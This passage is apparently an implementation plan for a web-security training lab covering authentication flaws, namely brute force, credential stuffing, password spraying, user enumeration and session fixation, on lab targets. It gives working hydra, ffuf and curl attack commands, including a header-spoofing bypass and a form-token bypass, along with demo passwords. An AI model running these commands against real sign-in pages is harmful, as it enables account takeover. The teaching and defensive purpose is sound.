    - `refuse(…, { form: false })` renders no `<form>` and no hidden input;
    - with `nav.carry = "sid=…"`, every `href` and `action` in the invoices page carries it, and links to
      other origins (none today) would not;
    - `adopt` on an unknown token creates it; `issued` is false for a token never created.
  - `portal-views`: `codePage` escapes the masked address and renders no form when `form: false`.
- [ ] **Step 2:** `docker compose up -d --build --wait portal postgres mail && node --test test/stack/portal-app.test.ts && npm test` → FAIL.
- [ ] **Step 3: Implement.** Every existing portal and A01 test must pass unchanged (run
  `node --test test/stack/a01-*.test.ts` once).
- [ ] **Step 4:** the same → PASS; `npm run check` → PASS.
- [ ] **Step 5: Commit** "Portal plumbing for the A07 lessons: sign-in and gate seams, URL sessions,
  codes, tokens and real mail".

### Task 4: Intranet single sign-on for the A07 variants

**Files:**
- Create: `targets/intranet/src/sso.php`, `targets/intranet/data/staff-accounts.php`,
  `test/stack/sso.test.ts`.
- Modify: `targets/intranet/src/app.php`, `targets/intranet/src/layout.php`,
  `targets/intranet/www/nordvik.css`, `test/stack/helpers.ts`.

**Interfaces:**
- `staff-accounts.php`: username → `['name', 'title', 'hash']` for the twelve staff (ASCII usernames:
  `elin.bergstrom`, `freja.ostberg`), bcrypt cost 10 hashes computed once with `password_hash` and
  committed, each line `// secret-scan:allow`. Demo secrets: `henrik.dahl` `fjord-sysadmin-demo-only`,
  `linnea.forsberg` `Kanelbulle1`, `mattias.holmgren` `Vinter2021!`, everyone else
  `<first name>-sso-demo-only`.
- `sso.php`:
  ```php
  const NORDVIK_SSO_VARIANTS = ['brute-force-hydra', 'password-spraying', 'session-fixation'];
  const NORDVIK_SSO_COOKIE = 'NORDVIK_SSO';
  const NORDVIK_SSO_FIELDS = ['staff', 'secret'];
  function nordvik_sso_verify(string $staff, string $secret): ?array        // password_verify; an unknown name verifies against a dummy hash of the same cost
  function nordvik_sso_session(Request $req): void                          // session_name, save_path /tmp/nordvik-sso-sessions (0700, created on demand), cookie params: path = base, HttpOnly, SameSite=Lax; does not start the session or set strict mode
  function nordvik_sso_begin(Request $req): void                            // the safe start: nordvik_sso_session + use_strict_mode 1 + session_start (brute force and spraying use it)
  function nordvik_sso_complete(array $staff): void                         // the safe sign-in: session_regenerate_id(true), then $_SESSION['staff'] = username
  function nordvik_sso_staff(): ?array                                      // the signed-in account from $_SESSION, with its name and title
  function nordvik_sso_login_page(Request $req, ?string $message = null, int $status = 200, bool $form = true): Response // "Nordvik sign-in"; fields staff, secret (masked, QUIET); form:false = a "Try again" link
  function nordvik_sso_home(Request $req, array $staff): Response           // the directory, its top bar "Signed in as <username> · <title>" and a Sign out button (POST sso/logout)
  function nordvik_client_key(Request $req, bool $trustForwarded): string  // REMOTE_ADDR, or the first X-Forwarded-For value when trusted
  function nordvik_counter_add(string $scope, string $key, int $windowSeconds): int   // records a failure, returns the count in the window
  function nordvik_counter_count(string $scope, string $key, int $windowSeconds): int
  function nordvik_sso_handler(Closure $throttle, Closure $failed): Closure // the brute-force and spraying modes' whole handler, below
  ```
  - `nordvik_sso_handler` returns a mode's `Closure(Request): Response`:
    - `GET sso/login` (signed in → 303 to the base), `POST sso/login` (fields `staff`, `secret` only),
      `POST sso/logout`, `''` → home when signed in, else 303 `sso/login`; it starts the session with
      `nordvik_sso_begin`;
    - `$throttle(Request $req, string $staff): ?Response` runs before the verify (a refusal, or null);
      `$failed(Request $req, string $staff): void` runs after a wrong secret;
    - wrong secret → "Wrong staff ID or password." (200); success → `nordvik_sso_complete`, 303 to the base.
    - So a brute-force or spraying mode file is only its two closures: the Fix diff is the throttle.
  - Counters live in `/tmp/nordvik-sso/<scope>.json` (`scope` = `<variant>-<mode>`), read and written
    under `flock`, pruned to the window on every write, at most 500 keys per file.
- `app.php`: for a variant in `NORDVIK_SSO_VARIANTS`, the empty path goes to the mode's handler too
  (the directory is behind the sign-in there).
- `layout.php`: `nordvik_page(string $title, string $active, string $mainHtml, string $base, ?array $staff = null)`;
  with `$staff` the top bar shows that account and Sign out; without it, today's implicit staff.
- `helpers.ts`:
  - `A07_STAFF` (the twelve usernames, names and demo secrets; Task 4's test compares it with the
    PHP file through `intranetExec`);
  - `clearIntranetTmp()` also removes `/tmp/nordvik-sso` and `/tmp/nordvik-sso-sessions`;
  - `intranetSignIn(base: string, staff: string, secret: string): Promise<string>` (the cookie pair,
    asserting a 303);
  - `traceCursor(variant, "intranet", mode)` posts its sentinel with `php -r` (the intranet has no
    Node).

- [ ] **Step 1: Failing tests** (`sso.test.ts`, through a test-only fixture variant registered by the
  test with `intranetExec` calling `nordvik_route` on a temporary registry, so no lesson is needed yet):
  - "every staff hash verifies its demo secret, and nothing else";
  - "an unknown staff ID takes about as long as a wrong password" (12 samples each through
    `intranetExec`, medians within 40 ms: the dummy hash);
  - "a counter counts within its window and per scope" (two scopes, one key);
  - "the signed-in home page shows the account and Sign out, and fits" (HTML check of the top bar);
  - "the plain intranet still shows henrik.dahl without a sign-in" (`/`);
  - "nordvik_sso_handler with no throttle signs in, refuses a wrong secret and signs out" (the fixture
    variant's mode is `nordvik_sso_handler(fn () => null, fn () => null)`; the session id changes at
    sign-in).
  - "traceCursor works for the intranet".
- [ ] **Step 2:** `docker compose up -d --build --wait intranet && node --test test/stack/sso.test.ts` → FAIL.
- [ ] **Step 3: Implement.** Existing intranet tests pass unchanged
  (`node --test test/stack/a03-cmdi-*.test.ts test/stack/a01-path-traversal*.test.ts`).
- [ ] **Step 4:** → PASS; `npm run check` → PASS.
- [ ] **Step 5: Commit** "Intranet single sign-on, sessions and failure counters for the A07 lessons".

### Task 5: The victim bot: Henrik on the intranet, and "opens the attacker's link"

**Files:**
- Modify: `packages/trace/src/victim.ts`, `victim/src/actions.ts`, `victim/src/server.ts`,
  `docker-compose.yml` (victim env `INTRANET_PORT`, `depends_on.intranet: service_healthy`),
  `test/stack/containment-runtime.test.ts`.
- Test: `test/unit/victim-contract.test.ts`, `test/unit/victim-actions.test.ts`, `test/stack/victim.test.ts`.

**Interfaces:**
- `VICTIM_ACTIONS` gains (and `target` gains `"intranet"`):
  ```ts
  "erik-follows-attacker-link": { who: "erik.lund", target: "portal", label: "Erik opens the attacker's link and signs in where it takes him", path: pagesMatching("phish/portal-sid") },
  "henrik-follows-attacker-link": { who: "henrik.dahl", target: "intranet", label: "Henrik opens the attacker's link and signs in to the intranet", path: pagesMatching("phish/sso") },
  ```
- `actions.ts`:
  - `IDENTITIES` gains `henrik.dahl` (`fjord-sysadmin-demo-only`, `// secret-scan:allow`); the intranet's
    sign-in fields are `staff` and `secret`;
  - `Ports` gains `intranet`; `LANDING.intranet = { "henrik.dahl": "" }` (the directory);
  - `<who>-follows-attacker-link <path>`:
    1. go to `http://127.0.0.1:<collector>/<path>/<mode>`;
    2. the page must now be the target's sign-in page under the mode base (`login` or `sso/login`,
       any query), else the run fails with `the link did not lead to the sign-in page → <url>`;
    3. sign in typed; log `signed in → <final path and query>`; the landing is checked as today.
- `server.ts`: a fourth forwarder, `127.0.0.1:${INTRANET_PORT}` → `10.68.0.13:8080`.

- [ ] **Step 1: Failing tests.**
  - Contract: `"henrik-follows-attacker-link phish/sso-issued"` parses; `"…phish/portal-sid"` for Henrik
    and `"erik-follows-attacker-link csrf/refund"` throw.
  - `victim-actions`: the sign-in-page check accepts `…/v/x/naive/login?sid=…` and
    `…/v/x/naive/sso/login`, and refuses the collector's own URL.
  - `victim.test.ts`: "Henrik follows the attacker's link and signs in" — `todo` until Task 11 flips it.
  - `containment-runtime`: from the victim, `http://10.68.0.13:8080/healthz.php` → `ok`.
- [ ] **Step 2:** `npm test` → FAIL.
- [ ] **Step 3: Implement.**
- [ ] **Step 4:** `npm run check` → PASS; `docker compose up -d --build --wait victim && node --test test/stack/victim.test.ts test/stack/containment-runtime.test.ts` → PASS.
- [ ] **Step 5: Commit** "The victim bot signs in to the intranet and follows the attacker's links".

---

### Task 6: `brute-force-hydra`: guessing one staff password (intranet)

**Story.** The intranet's new single sign-on lets staff sign in from home. Linnea from IT chose
`Kanelbulle1`. The sign-in has no limit, so hydra walks a 40-word list. The naive fix counts failures
per client address, but takes the address from `X-Forwarded-For` "because we're behind a proxy", so
the attacker sends a new address with every guess.

**Files:**
- Create: `targets/intranet/src/variants/brute-force-hydra/{vulnerable.php,naive.php,fixed.php}`,
  `content/A07/brute-force/hydra.md`, `test/stack/a07-brute-force-hydra.test.ts`.
- Modify: `src/variants.php`, `test/browser/a07-authentication.spec.ts`, `.claude-standards`.

**Interfaces:** each mode file returns `nordvik_sso_handler($throttle, $failed)` (Task 4).
- vulnerable: `$throttle = fn () => null`, `$failed = fn () => null`.
- naive: key `nordvik_client_key($req, true)`; at 5 failures in 900 s → 429 "Too many failed sign-ins
  from your address. Try again in 15 minutes." (`form: false`); `$failed` adds to that key.
- fixed: key = the lowercased staff ID (`nordvik_client_key($req, false)` is not used for the lock);
  at 5 failures in 900 s → 429 "This account is locked for 15 minutes after too many failed sign-ins."
  (`form: false`), the same page whether or not the account exists; `$failed` adds to that key.

**Payloads and results:**

| mode | attack | result |
|---|---|---|
| vuln | hydra, 40 passwords | `login: linnea.forsberg   password: Kanelbulle1` |
| naive | hydra | no password found; 429 from the 6th guess |
| naive | ffuf pitchfork with `a07-forwarded.txt` | one 303, `Kanelbulle1` |
| fixed | both | nothing; the 6th guess on is 429, the right password included |

**Demo fences:**
1. `attacker-terminal`:
   `hydra -I -t 4 -l linnea.forsberg -P /opt/wordlists/a07-passwords.txt intranet -s 8080 http-post-form '/v/brute-force-hydra/vulnerable/sso/login:staff=^USER^&secret=^PASS^:S=Location'`
   (the success condition as Task 1 confirmed);
2. `victim`: `linnea.forsberg`, then `victim`: `Kanelbulle1` (sign in, see "Signed in as linnea.forsberg");
3. naive: fence 1 for `naive`;
4. naive: `ffuf -s -t 4 -mode pitchfork -w /opt/wordlists/a07-passwords.txt:PASS -w /opt/wordlists/a07-forwarded.txt:IP -u http://intranet:8080/v/brute-force-hydra/naive/sso/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' -H 'X-Forwarded-For: IP' -d 'staff=linnea.forsberg&secret=PASS' -mc 303`;
5. fixed: fences 1 and 4 for `fixed`.
Before Naive and before Fixed: "Reset the intranet first."

- [ ] **Step 1: Failing stack tests** (`beforeEach(clearIntranetTmp)`):
  - "vulnerable: hydra finds Linnea's password" (fence 1 through `inAttacker`; exactly one `login:` line);
  - "naive: the sixth failure from one address is 429, and hydra finds nothing";
  - "naive: a new X-Forwarded-For per guess walks past the counter" (fence 4 prints `Kanelbulle1`);
  - "fixed: the account locks after five failures; the right password is then refused" (and in a fresh
    state the right password signs in: the lock, not the password, refused it);
  - "fixed: X-Forwarded-For changes nothing";
  - "a throttled answer is not a hydra hit" (naive's hydra output has no `login:` line).
- [ ] **Step 2:** `docker compose up -d --build --wait intranet attacker && node --test test/stack/a07-brute-force-hydra.test.ts` → FAIL.
- [ ] **Step 3: Implement** and write the lesson.
  - Why quotes vulnerable's `$throttle = fn () => null` and naive's `nordvik_client_key($req, true)`.
  - Fix: limit per account (and per source, from the socket only), say what it costs (a lockout is a
    denial of service for Linnea: prefer backoff, notification, MFA), and that a proxy's header is
    only trusted from the proxy.
- [ ] **Step 4:** PASS. Browser cases:
  - vulnerable: `attacker` = fence 1, prints `/password: Kanelbulle1/`; then sign in as Linnea →
    `.who` `/linnea\.forsberg/`;
  - naive: `attacker` = fence 4; then the same sign-in;
  - fixed: `attacker` = fence 1; then the right password → `p.alert` `/locked for 15 minutes/`;
  - the sign-in page and the lock page fit.
- [ ] **Step 5: Commit** "A07 brute force with hydra on the intranet sign-in".

### Task 7: `credential-stuffing`: a leaked list from another site (portal)

**Story.** A hiking forum, Fjallgear, was breached; its `user:password` list circulates. Sofia and Lars
used the same password at Nordvik. The portal's sign-in has no defence, so hydra replays the list. The
naive fix adds a one-time `form_token` to the sign-in form "to stop bots": hydra posts blindly and fails,
but a loop that loads the form first passes. Fixed screens every successful sign-in against a breach
corpus and sends a reset instead of a session.

**Files:**
- Create: `targets/portal/src/variants/credential-stuffing/{stuffing.ts,breached-sha1.txt,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/credential-stuffing/leaked-list.md`, `test/stack/a07-credential-stuffing.test.ts`.

**Interfaces:**
- `stuffing.ts`:
  - `stuffingRouter(deps, opts: { signIn: SignIn; loginFields?: (req) => Safe })` = `createPortal(deps, opts)`;
  - `export const FORM_TOKENS: { issue(): string; take(token: string): boolean }` factory
    `createFormTokens(max = 1000, ttlMs = 600_000)` (random 32-hex, single use);
  - `export function breached(secret: string): boolean` (SHA-1 hex in `breached-sha1.txt`: every
    password of `fjallgear-leak.txt` plus 20 common ones).
- vulnerable: no `signIn` (the default).
- naive: `loginFields: () => html\`<input type="hidden" name="form_token" value="${tokens.issue()}">\``;
  `signIn`: `if (!tokens.take(field(req, "form_token"))) return kit.refuse("Your sign-in form has expired. Open the sign-in page and try again.", { form: false })`, then the default.
- fixed: `signIn`: `check`; on a hit with `breached(kit.secret)` → `sendMail` "Your Nordvik password
  was found in a data breach" and `kit.refuse("This password appeared in a data breach on another site. Choose a new one with Forgot your password.", { form: false })`;
  no session. Otherwise the default.

**Payloads and results:**

| mode | attack | result |
|---|---|---|
| vuln | `hydra -C fjallgear-leak.txt` | `sofia.nyman` / `cloudberry-jam-3` and `lars.holm` / `northern-lights-9` |
| naive | the same | no hits (every post lacks the form token) |
| naive | a curl loop that loads the form first | the same two 303s |
| fixed | both | no session; Sofia's and Lars's mailboxes get the breach notice |

**Demo fences:**
1. `attacker-terminal`: `head -n 5 /opt/wordlists/fjallgear-leak.txt`;
2. `attacker-terminal`:
   `hydra -I -t 4 -C /opt/wordlists/fjallgear-leak.txt portal -s 3000 http-post-form '/v/credential-stuffing/vulnerable/login:customer=^USER^&secret=^PASS^:S=Location'`;
3. `attacker-terminal`: the jar sign-in as Sofia and `grep -o 'Welcome back, [^<]*'` on `invoices`;
4. naive: fence 2 for `naive`;
5. naive:
   `while IFS=: read -r u p; do t=$(curl -s -c ~/naive.jar http://portal:3000/v/credential-stuffing/naive/login | grep -o 'name="form_token" value="[0-9a-f]*"' | cut -d'"' -f4); curl -s -b ~/naive.jar -o /dev/null -w "%{http_code} $u\n" -X POST http://portal:3000/v/credential-stuffing/naive/login --data-urlencode "customer=$u" --data-urlencode "secret=$p" -d "form_token=$t"; done < /opt/wordlists/fjallgear-leak.txt | grep '^303'`;
6. fixed: fences 2 and 5 for `fixed` (jar `~/fixed.jar`).

- [ ] **Step 1: Failing stack tests** (`beforeEach(resetA07Portal)`):
  - "vulnerable: hydra finds the two reused passwords";
  - "naive: a post without a fresh form token is refused, and the refusal carries no token";
  - "naive: loading the form before each post passes";
  - "fixed: a breached password gets a notice and no session, and the customer is mailed"
    (`readMailbox` for Sofia);
  - "fixed: a password not in the corpus still signs in" (Erik);
  - unit: "every leaked password is in the breach corpus" (in `a07-wordlists.test.ts`).
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson.
  - Why quotes vulnerable's whole body, `export const vulnerable: ModeFactory = (deps) => stuffingRouter(deps, {}).router;`
    (the flaw is what is missing), and naive's `tokens.take(` line.
  - Fix: screen passwords against known breaches (k-anonymity range queries in production, a local
    corpus here), then MFA and per-source limits; an anti-bot token is not a defence.
- [ ] **Step 4:** PASS. Browser cases: each mode's attacker run, then in the frame Sofia signs in →
  vulnerable and naive `h1` `/Welcome back, sofia\.nyman/`, fixed `p.alert` `/data breach/`; pages fit.
- [ ] **Step 5: Commit** "A07 credential stuffing on the portal with a leaked forum list".

### Task 8: `password-spraying`: one password against every staff account (intranet)

**Story.** After the brute-force report, the sign-in locks an account after five failures. The
attacker turns it around: one likely password, `Vinter2021!`, against every name on the public staff
list. One failure per account never locks anything, and Mattias in purchasing used it. Fixed adds a
per-source limit across accounts (from the socket, not a header).

**Files:**
- Create: `targets/intranet/src/variants/password-spraying/{vulnerable.php,naive.php,fixed.php}`
  (each returns `nordvik_sso_handler($throttle, $failed)`), `content/A07/password-spraying/one-password.md`,
  `test/stack/a07-password-spraying.test.ts`.

**Interfaces:**
- vulnerable: no throttle.
- naive: per-account lock, 5 in 900 s (as Task 6's fixed), 429 "This account is locked for 15 minutes
  after too many failed sign-ins."
- fixed: the per-account lock **and** per source (`nordvik_client_key($req, false)`): 5 failures in
  900 s across accounts → 429 "Too many failed sign-ins from your address. Try again in 15 minutes."

**Payloads and results:**

| mode | attack | result |
|---|---|---|
| vuln | spray `Vinter2021!` over `a07-staff.txt` | `mattias.holmgren` |
| naive | hydra on Mattias with `a07-passwords.txt` (the plain guess) | locked at the 6th; nothing |
| naive | the spray | `mattias.holmgren` |
| fixed | both | nothing; the source is cut off at the 6th failure (Mattias is 10th) |

**Demo fences:**
1. `attacker-terminal`: `cat /opt/wordlists/a07-staff.txt | head -n 4` (the names from the directory);
2. `attacker-terminal`:
   `hydra -I -t 4 -L /opt/wordlists/a07-staff.txt -p 'Vinter2021!' intranet -s 8080 http-post-form '/v/password-spraying/vulnerable/sso/login:staff=^USER^&secret=^PASS^:S=Location'`;
3. naive: the plain guess `hydra -I -t 4 -l mattias.holmgren -P /opt/wordlists/a07-passwords.txt …/naive/…`;
4. naive: fence 2 for `naive`;
5. fixed: fences 3 and 2 for `fixed`.
"Reset the intranet first" before Naive's spray (the plain guess locked Mattias) and before Fixed.

- [ ] **Step 1: Failing stack tests** (`beforeEach(clearIntranetTmp)`):
  - "vulnerable: the spray finds Mattias";
  - "naive: guessing one account locks it" and "naive: the spray, one failure per account, finds him";
  - "fixed: the spray is cut off after five failures from one source, and Mattias's right password is
    then refused" (and accepted in a fresh state);
  - "fixed: X-Forwarded-For does not reset the source limit".
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes naive's per-account key; Fix centres on
  the source limit, plus banning common passwords at set time and MFA.
- [ ] **Step 4:** PASS. Browser cases: attacker runs, then Mattias signs in in the frame (vulnerable,
  naive → `.who` `/mattias\.holmgren/`; fixed → `/Too many failed sign-ins/`); pages fit.
- [ ] **Step 5: Commit** "A07 password spraying against the intranet's staff accounts".

### Task 9: `user-enum-messages`: the sign-in tells who has an account (portal)

**Story.** The sign-in says "No customer with that username." or "Wrong password for that customer.",
so ffuf sorts a list of names into customers and strangers. The naive fix gives the sign-in one message,
but "Forgot your password?" still answers "No customer uses that address." for strangers.

**Files:**
- Create: `targets/portal/src/variants/user-enum-messages/{enumeration.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/user-enumeration/error-messages.md`, `test/stack/a07-user-enum-messages.test.ts`.

**Interfaces:**
- `enumeration.ts`: `enumerationRouter(deps, opts: { signIn?: SignIn; resetNotice?: PortalOptions["resetNotice"] })`.
- vulnerable:
  - `signIn`: `lookup()`; none → `refuse("No customer with that username.")`; wrong →
    `refuse("Wrong password for that customer.")`;
  - `resetNotice: (a, known) => known ? { notice: \`We have sent a 6-digit code to ${a}.\`, stage: "code" } : { notice: \`No customer uses ${a}.\`, stage: "ask" }`.
- naive: the default `signIn`; the same `resetNotice` as vulnerable.
- fixed: the default `signIn` and the default (neutral) `resetNotice`. The two answers are byte-identical
  for a known and an unknown name or address, status included.

**Payloads and results:**

| mode | tool | result |
|---|---|---|
| vuln | ffuf on `login` with `-mr 'Wrong password for that customer'` | the five real usernames |
| naive | the same | nothing |
| naive | ffuf on `reset` with `a07-emails.txt` and `-mr 'We have sent a 6-digit code'` | the five real addresses |
| fixed | both | nothing |

**Demo fences:**
1. `victim`: `nils.ek` / `x`, then `victim`: `erik.lund` / `x` (two messages);
2. `attacker-terminal`:
   `ffuf -s -w /opt/wordlists/a07-customers.txt -u http://portal:3000/v/user-enum-messages/vulnerable/login -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'customer=FUZZ&secret=x' -mr 'Wrong password for that customer'`;
3. naive: fence 2 for `naive`, then
   `ffuf -s -w /opt/wordlists/a07-emails.txt -u http://portal:3000/v/user-enum-messages/naive/reset -X POST -H 'Content-Type: application/x-www-form-urlencoded' -d 'address=FUZZ' -mr 'We have sent a 6-digit code'`;
4. fixed: both for `fixed`.
The reset requests mail real codes; "Reset the customer portal first" before Fixed (the reset cap of
3 codes per 15 minutes would otherwise change no answer, but keeps the mailboxes tidy).

- [ ] **Step 1: Failing stack tests** (`beforeEach(resetA07Portal)`):
  - "vulnerable: the two sign-in messages tell customers from strangers" and "ffuf prints exactly the
    five usernames";
  - "naive: the sign-in answers alike, the reset does not";
  - "fixed: sign-in and reset bodies are byte-identical for erik.lund and nils.ek, status included"
    (normalise nothing but the `next` value);
  - "fixed: the reset still mails Erik a code".
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes the two `refuse(` lines and naive's
  `No customer uses`. Fix: one answer for every path (sign-in, reset, sign-up), and name timing as the
  next leak (Task 10).
- [ ] **Step 4:** PASS. Browser cases: the two messages in the frame (vulnerable), naive's reset
  notice for `nils.ek@nordvik.example` → `/No customer uses/`, fixed → the neutral notice for both; fit.
- [ ] **Step 5: Commit** "A07 user enumeration through the portal's sign-in and reset messages".

### Task 10: `user-enum-timing`: the failure delay that only customers get (portal)

**Story.** To slow down guessing, a wrong password waits 200 ms. A username that doesn't exist answers
at once: there's no account to protect. That difference is a list of customers. The naive fix adds a
random wait for unknown names; one request is now a coin toss, but the average of ten still separates
them.

**Files:**
- Create: `targets/portal/src/variants/user-enum-timing/{timing.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/user-enumeration/response-timing.md`, `test/stack/a07-user-enum-timing.test.ts`.

**Interfaces:**
- `timing.ts`: `export const FAIL_DELAY_MS = 200`; `timingRouter(deps, signIn: SignIn)`; every refusal
  is `MESSAGES.invalid`; a `note` `failure delay: <ms> ms (<known customer|unknown name>)`.
- vulnerable: `lookup()`; none → refuse at once; wrong → `await sleep(FAIL_DELAY_MS)`, refuse.
- naive: none → `await sleep(randomInt(0, FAIL_DELAY_MS + 1))`, refuse; wrong → as vulnerable.
- fixed: `CONSTANT_LOGIN_SQL` (in `fixed.ts`): one query that runs `crypt($2, …)` against the stored
  hash or, for an unknown name, against `DUMMY_HASH` (a bcrypt cost-8 hash of a random string,
  committed), and returns the customer only when the name exists and the hash matches; every failure
  waits `FAIL_DELAY_MS`.

**Statistics (R5), per username, 12 samples after one warm-up:**
- vulnerable: `median(erik) − median(nils.ek) ≥ 150 ms`, and at least 10 of 12 `nils.ek` samples `< 120 ms`;
- naive, the plain attack: classify 25 unknown names from `a07-customers.txt` by one request each with
  vulnerable's rule ("slower than 120 ms is a customer") → at least 3 false customers (so one request
  doesn't work);
- naive, the bypass: for 3 customers and 6 unknown names, `mean ≥ 170 ms` exactly for the customers;
- fixed: `|median(erik) − median(nils.ek)| < 40 ms` and `|mean(erik) − mean(nils.ek)| < 40 ms`.

**Demo fences:**
1. `attacker-terminal`:
   `for u in erik.lund nils.ek; do curl -s -o /dev/null -w "$u %{time_total}\n" -X POST http://portal:3000/v/user-enum-timing/vulnerable/login -d customer=$u -d secret=wrong-guess; done`;
2. naive: fence 1 for `naive` (three runs: the numbers overlap);
3. naive:
   `for u in erik.lund nils.ek sofia.nyman olle.berg; do for i in $(seq 10); do curl -s -o /dev/null -w '%{time_total}\n' -X POST http://portal:3000/v/user-enum-timing/naive/login -d customer=$u -d secret=wrong-guess; done | python3 -c "import sys,statistics as s; print('$u', round(s.mean(float(x) for x in sys.stdin)*1000), 'ms')"; done`;
4. fixed: fences 1 and 3 for `fixed`.

- [ ] **Step 1: Failing stack tests** as the Statistics list, plus "the lesson's averaging fence prints
  a mean per name" (fence 3 through `inAttacker`, its numbers not asserted). Each test logs what it
  measured.
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes vulnerable's early `return kit.refuse` for
  an unknown name, and naive's `randomInt(0, FAIL_DELAY_MS + 1)`. Fix: do the same work on every path
  (a dummy hash), then the same delay; jitter only adds noise that averaging removes.
- [ ] **Step 4:** PASS (run the file three times in a row; all green). Browser cases: the sign-in
  refusal page for both names shows the same message and fits (no timing in the browser).
- [ ] **Step 5: Commit** "A07 user enumeration through the portal's response timing".

### Task 11: `session-fixation`: the attacker picks Henrik's session id (intranet)

**Story.** The intranet keeps sessions with PHP's defaults: `session.use_strict_mode` is off, so PHP
accepts any session id a browser brings, and the sign-in never changes it. The attacker's link sets
`NORDVIK_SSO=fixatedbyattacker…` (any `127.0.0.1` port may set it: R7) and sends Henrik on to the real
sign-in. Henrik signs in; the attacker's id is now his. The naive fix turns on strict mode: PHP refuses
unknown ids, but the attacker's page first asks the intranet for a real one.

**Files:**
- Create: `targets/intranet/src/variants/session-fixation/{signin.php,vulnerable.php,naive.php,fixed.php}`,
  `content/A07/session-management/fixation.md`, `test/stack/a07-session-fixation.test.ts`.
- Modify: `test/stack/attacker-pages.test.ts` and `test/stack/victim.test.ts` (flip their `todo`s).

**Interfaces:**
- `signin.php`: `nordvik_fixation_handler(Closure $start, Closure $signedIn): Closure`; `$start(Request)`
  begins the session (the mode's lines), `$signedIn(array $staff)` runs after the secret is right; both
  write `session` trace events with the id's first 8 characters.
- vulnerable: `$start`: `nordvik_sso_session($req); ini_set('session.use_strict_mode', '0'); session_start();`;
  `$signedIn`: `$_SESSION['staff'] = $staff['username'];`.
- naive: `ini_set('session.use_strict_mode', '1')`; the same `$signedIn`.
- fixed: strict mode on; `$signedIn`: `session_regenerate_id(true); $_SESSION['staff'] = …;`.

**Payloads and results:**

| mode | link | Henrik's id after sign-in | attacker's replay |
|---|---|---|---|
| vuln | `phish/sso` | `fixatedbyattacker7a7a…` | "Signed in as henrik.dahl" |
| naive | `phish/sso` | a new id (strict mode) | the sign-in page |
| naive | `phish/sso-issued` | the id the collector logged | "Signed in as henrik.dahl" |
| fixed | both | a new id | the sign-in page |

**Demo fences:**
1. `attacker-web`: `phish/sso` (the presenter plays Henrik and signs in with `victim` fences
   `henrik.dahl` / `fjord-sysadmin-demo-only`);
2. `victim-bot`: `henrik-follows-attacker-link phish/sso`;
3. `attacker-terminal`:
   `curl -s -b 'NORDVIK_SSO=fixatedbyattacker7a7a7a7a7a7a7a7' http://intranet:8080/v/session-fixation/vulnerable/ | grep -o 'Signed in as <strong>[^<]*'`;
4. naive: fences 2 and 3 for `naive` (refused), then `victim-bot`
   `henrik-follows-attacker-link phish/sso-issued` and
   `sid=$(grep -o 'fixation: NORDVIK_SSO=[A-Za-z0-9,-]*' ~/collector.log | tail -1 | cut -d= -f2); curl -s -b "NORDVIK_SSO=$sid" http://intranet:8080/v/session-fixation/naive/ | grep -o 'Signed in as <strong>[^<]*'`;
5. fixed: both for `fixed`.

- [ ] **Step 1: Failing stack tests** (`beforeEach`: `clearIntranetTmp()`, `clearCollector()`):
  - "vulnerable: the tossed id becomes Henrik's session" (bot run, then the replay; the trace's
    `signed in` event carries `fixateda`);
  - "naive: strict mode replaces an unknown id, so the chosen id is useless";
  - "naive: an id the intranet issued is kept through the sign-in" (bot with `sso-issued`; replay);
  - "fixed: the id changes at sign-in for both links, and the old one is signed out";
  - "PHP strict mode is off by default in this image" (`intranetExec("echo ini_get('session.use_strict_mode');")`
    → `0`: the lesson's premise).
- [ ] **Step 2:** FAIL.
- [ ] **Step 3: Implement** and write the lesson. Why quotes `ini_set('session.use_strict_mode', '0');`
  and the sign-in without a regenerate. Fix centres on `session_regenerate_id(true)`; strict mode alone
  is the naive fix. Name the real-world tosser (a sibling subdomain) and `__Host-` cookies.
- [ ] **Step 4:** PASS. Browser cases (`TerminalCase`):
  - vulnerable: `openAttacker: 0` with `address` = the intranet's `sso/login` URL, sign in as Henrik
    → `.who` `/henrik\.dahl/`; `afterwards` = fence 3, prints `/henrik\.dahl/`;
  - naive (both links) and fixed in the same shape;
  - the sign-in page fits.
- [ ] **Step 5: Commit** "A07 session fixation on the intranet's PHP sessions".

### Task 12: `session-logout`: Sign out that leaves the session alive (portal)

**Story.** "Keep me signed in" sets a long-lived remember-me cookie. Sign out only deletes the cookies
in the browser: the session stays valid on the server, so any copy of the cookie (an infostealer, a
shared computer, the XSS lessons) keeps working. The naive fix destroys the session at sign-out but
forgets the remember-me token, which quietly signs the copy back in.

**Files:**
- Create: `targets/portal/src/variants/session-logout/{remember.ts,vulnerable.ts,naive.ts,fixed.ts}`,
  `content/A07/session-management/logout.md`, `test/stack/a07-session-logout.test.ts`.

**Interfaces:**
- `remember.ts`:
  - `rememberRouter(deps, logout: Logout)` = `createPortal(deps, { builtin: { logout: false }, loginFields: remember checkbox, signIn: default plus remember })`;
  - with `remember=on`, the sign-in stores `sha256(token)` in `remember_tokens` (scope) and sets
    `nordvik_portal_remember` (HttpOnly, SameSite=Lax, Path = base, Max-Age 30 days);
  - a request with no live session and a valid remember cookie gets a new session (`session: restored
    from remember-me`);
  - `type Logout = (req: Request, res: Response, ctx: { sessions: Sessions; token?: string; remember?: string; clearCookies(): void; revokeRemember(): Promise<void>; base: string }) => Promise<void>`.
- vulnerable: `ctx.clearCookies(); res.redirect(303, "login")`.
- naive: `ctx.sessions.destroy(ctx.token); ctx.clearCookies(); res.redirect(303, "login")`.
- fixed: destroy, `await ctx.revokeRemember()`, clear, redirect.

**Payloads and results (Anna's own copy stands in for a stolen one):**

| mode | replay after Sign out | result |
|---|---|---|
| vuln | the session cookie | "Welcome back, anna.berg" |
| naive | the session cookie | 303 to `login` |
| naive | the whole copied jar (remember-me) | "Welcome back, anna.berg" |
| fixed | both | 303 to `login` |

**Demo fences** (per mode, jar `~/<mode>.jar`, copy `~/stolen-<mode>.jar`):
